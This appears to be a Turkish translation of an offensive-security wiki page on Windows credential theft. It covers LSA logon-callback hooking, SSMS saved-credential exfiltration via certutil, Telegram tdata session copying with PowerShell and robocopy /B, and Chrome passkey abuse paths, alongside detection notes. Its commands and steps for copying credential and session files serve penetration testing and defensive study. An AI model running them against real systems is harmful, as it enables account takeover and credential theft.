## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>LSA Oturum Açma Geri Çağrısının Araya Girilerek Yakalanması (LsaApLogonUserEx2)

Bazı araçlar, LSA oturum açma geri çağrısı `LsaApLogonUserEx2` araya girerek **düz metin oturum açma parolalarını** yakalar. Bu yöntemde, kimlik bilgilerinin (karma oluşturulmadan önce) **oturum açma sırasında** yakalanması, ardından diske yazılması veya operatöre döndürülmesi için kimlik doğrulama paketi geri çağrısı kancalanır ya da sarmalanır. Bu genellikle LSA'ya enjekte olan veya LSA'ya kaydolan bir yardımcı araçla uygulanır; araç ardından her başarılı etkileşimli/ağ oturumu açma olayını kullanıcı adı, etki alanı ve parolayla birlikte kaydeder.<sup>[[1]](#references)</sup>

İşleyişe ilişkin notlar:
- Yardımcı aracı kimlik doğrulama yoluna yüklemek için yerel yönetici/SYSTEM ayrıcalıkları gerekir.
- Yakalanan kimlik bilgileri yalnızca bir oturum açma gerçekleştiğinde görünür (kancaya bağlı olarak etkileşimli, RDP, hizmet veya ağ oturumu açma).

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>SSMS Kaydedilmiş Bağlantı Kimlik Bilgileri (sqlstudio.bin)

SQL Server Management Studio (SSMS), kaydedilmiş bağlantı bilgilerini kullanıcı başına bir `sqlstudio.bin` dosyasında saklar. Özel döküm araçları dosyayı ayrıştırıp kaydedilmiş SQL kimlik bilgilerini kurtarabilir. Yalnızca komut çıktısı döndüren kabuklarda dosya çoğunlukla Base64 olarak kodlanıp stdout'a yazdırılarak dışarı aktarılır.<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

Operatör tarafında dosyayı yeniden oluşturun ve kimlik bilgilerini kurtarmak için döküm aracını yerel olarak çalıştırın:

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Chrome DevTools Protokolü aracılığıyla tarayıcı oturumu ve çerez hırsızlığı

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Telegram Desktop `tdata` oturumunun çalınması

Telegram Desktop, yetkilendirme ve hesap durumunu **`tdata`** dizininde saklar. Kopyalanan bir oturum, yetkilendirme geçerliliğini koruduğu sürece hesap parolası olmadan kimlik doğrulamak için uyumlu araçlarla yüklenebilir; yerel veri şifrelemesi etkinse hırsızın ayrıca geçiş koduna da ihtiyacı vardır. Kimliği doğrulanmış bir oturum; kimlik verilerini, sohbet ve üyelik meta verilerini, mesajları ve indirilebilir medyayı açığa çıkarabilir.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>Keşif ve edinme

Hem kurulu hem de taşınabilir düzenleri arayın; Microsoft Store paket adları değişiklik gösterdiğinden `TelegramMessenge` içeren paket dizinlerini listeleyip `LocalCache\Roaming` alt ağaçlarını inceleyin.<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

Sıradan okuma işlemleri başarısız olursa ve işlem belirtecinde **zaten bulunan ve etkin olan** `SeBackupPrivilege` varsa, yedekleme duyarlı erişim bir alternatif sunar; bu yöntem ayrıcalığı edinmez veya işlemi yükseltmez. Gerekli belirteç ayrıcalıkları mevcutsa, `CreateFileW` ile `FILE_FLAG_BACKUP_SEMANTICS` yedekleme/geri yükleme semantiğini isteyebilir ve dosya güvenlik denetimlerini geçersiz kılabilir; ancak bu bayrak tek başına uyumsuz bir paylaşım kilidini aşamaz.<sup>[[10]](#references)[[11]](#references)</sup>

Kullanımda kilitli dosyalar için bir **Volume Shadow Copy** oluşturun/okuyun; ACL nedeniyle erişilemeyen dosyalar için `robocopy /B` yedekleme modunu kullanır ve dosya ile dizin ACL'lerini geçersiz kılar.<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

Bant genişliğini gözeten bir implant önce yalnızca dosya yolu envanterini gönderebilir, C2'den bir anlık görüntü tanımlayıcısı ile hâlihazırda depolanmış yolları alabilir ve yalnızca eksik dosyaları yükleyebilir. Bu nedenle, özyinelemeli `tdata` listelemesinin ardından yapılan küçük artımlı aktarımlar da oturum hırsızlığının başarılı olduğunu gösterebilir.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>Tespit ve kontrol altına alma

Telegram dışı bir işlemin `tdata` dizinine özyinelemeli erişimini; `SeBackupPrivilege` etkinleştirilmesi, yedekleme semantiğiyle dosya açma işlemleri, VSS etkinliği veya `/B` kullanan bir alt `robocopy.exe` süreciyle ilişkilendirin. Ayrıca, hem `%APPDATA%` hem de `%LOCALAPPDATA%\Packages` dizinlerinin hızla taranmasını ve ardından aynı işlemden giden bağlantılar kurulmasını araştırın. Ele geçirilme sonrasında, tanımadığınız oturumları sonlandırmak için **Ayarlar → Cihazlar** (veya **Gizlilik ve Güvenlik → Etkin Oturumlar**) bölümünü kullanın; yalnızca iki aşamalı doğrulamayı etkinleştirmek, daha önce çalınmış bir yetkilendirmeyi iptal etmez.<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Windows'ta Chrome'dan Passkey / WebAuthn kimlik bilgisi hırsızlığı

**Google Password Manager ile eşitlenen passkey'leri kullanan Chrome** yüklü bir Windows makinesinde **kurban kullanıcı** olarak kod yürütme elde edilirse, **yönetici/SYSTEM yetkisi olmadan bile** passkey'ler sömürü sonrası için ilgi çekici bir hedef hâline gelir.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>İlgi çekici yerel izler

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** , protobuf ile kodlanmış **`WebauthnCredentialSpecifics`** kayıtlarını saklar. Aynı kullanıcıya ait bir işlem, eşitlenmiş passkey'ler için **RP kimliğini**, **kullanıcı adını**, **kimlik bilgisi kimliğini** ve şifrelenmiş özel anahtar materyalini listeleyebilir.<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** , **`wrapped_identity_private_key`** gibi yerel cihaz kaydı durumunu ve eşitlenmiş kimlik bilgilerini kurtarmak için kullanılan sarılmış gizli anahtarı saklar.<sup>[[4]](#references)</sup>

Hızlı ön değerlendirme:

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>TPM'ye bağlı anahtar blob'ları yine de yerel imzalama oracle'ı olarak kötüye kullanılabilir

Tarayıcı, TPM destekli bir kimlik anahtarını **`NCRYPT_OPAQUE_KEY_BLOB`** olarak dışa aktarıp bu blob'u kullanıcının erişebildiği bir durumda saklıyorsa, kötü amaçlı yazılımın ham özel anahtarı çıkarması **gerekmez** . Blob'u **aynı makinede** yeniden içe aktararak yerel TPM'den saldırganın denetimindeki verileri imzalamasını isteyebilir:<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

Bunun anlamı şudur: **donanıma bağlama, cihaz dışına aktarmayı engeller ancak ele geçirilmiş uç noktada aynı kullanıcının kullanmasını engellemez**.

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>Pratik kötüye kullanım yolları

1. **Passkey / cihaz kimliği aktarımı**<sup>[[4]](#references)</sup>
   - Chrome'un LevelDB'sinden `WebauthnCredentialSpecifics` kayıtlarını listeleyin.
   - Bir geçiş anahtarıyla oturum açma işlemi başlatın ve yeni bir WebAuthn sorgulaması alın.
   - Bulut kimlik doğrulayıcı isteğinin bağlama bilgisini imzalamak için kurbandan çalınan `wrapped_identity_private_key` blob'unu kullanın.
   - Döndürülen onayı güvenen tarafa iletin.
   - Bu, RP'nin `userVerification=preferred` değerini kabul ettiği veya **`UV=0`** içeren onayları reddetmediği durumlarda özellikle değerlidir.
2. **Bekleyen UV anahtarı ele geçirme**<sup>[[4]](#references)</sup>
   - `passkey_enclave_state` öğesini silerek veya geçerli ve imzalı bir `device/forget` işlemi göndererek yeniden kaydı zorlayın.
   - Kayıt işlemi cihazı **`uv_key_pending`** durumunda bırakırsa, saldırganın kontrolündeki bir UV açık anahtarı kaydedin.
   - Sağlayıcı yeni UV anahtarı için tasdiki / güvenli donanım kaynağını doğrulamazsa, saldırganın anahtarıyla daha sonra yapılan imzalar **`UV=1`** olarak değerlendirilir.
3. **Ana sır / SDS kurtarma hırsızlığı**<sup>[[4]](#references)</sup>
   - Chrome'un senkronize edilmiş geçiş anahtarlarının ana sırrını getirmesi için kurtarma veya yeniden katılma işlemini zorlayın.
   - `passkey_enclave_state` öğesinin yeniden oluşturulmasını/değiştirilmesini izleyin, ardından düz metin hâlindeki **güvenlik alanı sırrı (SDS)** bellekte bulunduğu sırada Chrome belleğini dökün.
   - Kurtarılan SDS'yi kullanarak her `WebauthnCredentialSpecifics` kaydındaki şifrelenmiş alanların şifresini çözün ve taşınabilir WebAuthn özel anahtarlarını kurtarın.

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>DFIR / tespit fikirleri

- `passkey_enclave_state` öğesinin **silinmesini/yeniden oluşturulmasını** izleyin.<sup>[[4]](#references)</sup>
- Tarayıcı dışı işlemlerin Chrome'un **`Sync Data\LevelDB`** verilerine olağandışı erişimi konusunda uyarı verin.
- **Chrome bellek dökümleri** veya şüpheli işlemler arası bellek erişimi konusunda uyarı verin.
- Tekrarlanan **Google Şifre Yöneticisi kurtarma PIN'i** istemlerini veya beklenmedik yeniden kayıt işlemlerini araştırın.
- WebAuthn **`signCount`** değerinin senkronize edilmiş geçiş anahtarlarında genellikle işe yaramadığını ve sabit kalabileceğini unutmayın; bu nedenle klasik klon tespiti zayıftır.
## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Unit 42 – Yüksek Değerli Sektörleri Hedef Alan ve Yıllarca Tespit Edilmeyen Operasyonlara İlişkin Bir Soruşturma](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo: SMTP üzerinden Word VBA makrosuyla kimlik avı → hMailServer kimlik bilgilerinin şifresini çözme → SYSTEM yetkisi için Veeam CVE-2023-27532](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research – Ink Dragon'un İç Yüzü: Gizli Bir Saldırı Operasyonunun Aktarma Ağını ve İç İşleyişini Ortaya Çıkarma](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – Geçiş Anahtarını Ele Geçirme: Parolasız Kimlik Doğrulamada Yeni Bir Saldırı Yüzeyi](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / CNG anahtar depolama](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Windows'a Saldırı: Microsoft Sistemleri ve Ağları](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Active Directory Veri Deposu Gerçekte Nasıl Çalışır: NTDS.dit'in İçine Bir Bakış (1. Bölüm)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com - Uzak Lsass Bellek Dökümü Parolaları](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho, Still Araç Setiyle Siber Casusluk Cephaneliğini Genişletiyor](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – CreateFileW işlevi ve `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – Robocopy `/B` yedekleme modu](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [Telegram SSS – etkin oturumları sonlandırma](https://telegram.org/faq)
- [14] [Microsoft Learn: Uzak Kimlik Bilgisi Koruması ve Kısıtlanmış Yönetici](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn: Kimlik Bilgilerini Koruma ve Yönetme](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz - desteklenen girdiler ve hızlı başlangıç](https://github.com/nikaiw/VMkatz)
- [18] [0xdf - HTB: Kontrol Noktası](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 – QUIC ve Covert: Güneydoğu Asya Hükümetlerini Hedef Alan Yeni HTTP/3 Destekli RAT'ler](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
